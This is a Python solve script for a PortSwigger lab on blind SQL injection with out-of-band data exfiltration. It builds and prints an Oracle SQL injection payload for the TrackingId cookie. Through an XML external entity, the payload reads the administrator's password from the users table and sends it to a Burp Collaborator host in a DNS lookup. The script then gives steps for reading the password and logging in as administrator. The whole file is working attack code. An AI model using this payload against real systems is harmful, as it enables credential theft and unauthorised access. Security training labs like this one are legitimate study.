#!/usr/bin/env python3
"""
Solve script for PortSwigger Lab: Blind SQL injection with out-of-band data exfiltration.

Requires Burp Suite Professional with Burp Collaborator.
This script prints the payload — send it via the TrackingId cookie in Burp Repeater,
then read the administrator password from the DNS query in Burp Collaborator.
"""

import argparse


PAYLOAD_TEMPLATE = (
    "' UNION SELECT EXTRACTVALUE(xmltype('<?xml version=\"1.0\" encoding=\"UTF-8\"?>"
    "<!DOCTYPE root [ <!ENTITY %% remote SYSTEM "
    "\"http://\"||({subquery})||'.{collaborator}/\"> %%remote;]>'),'/l') FROM dual--"
)

SUBQUERY = "SELECT password FROM users WHERE username='administrator'"


def main():
    parser = argparse.ArgumentParser(
        description="Blind SQLi OOB exfiltration (Oracle) — print payload for Burp Repeater"
    )
    parser.add_argument("collaborator_host", help="Burp Collaborator subdomain (e.g. abc123.oastify.com)")
    args = parser.parse_args()

    payload = PAYLOAD_TEMPLATE.format(subquery=SUBQUERY, collaborator=args.collaborator_host)
    print("[*] Append this to your TrackingId cookie value:")
    print()
    print(payload)
    print()
    print("[*] Steps:")
    print("  1. Send a GET / request with the malicious TrackingId cookie in Burp Repeater")
    print("  2. Poll Burp Collaborator")
    print(f"  3. The DNS query hostname will be: <password>.{args.collaborator_host}")
    print("  4. Log in as administrator with the extracted password")


if __name__ == "__main__":
    main()
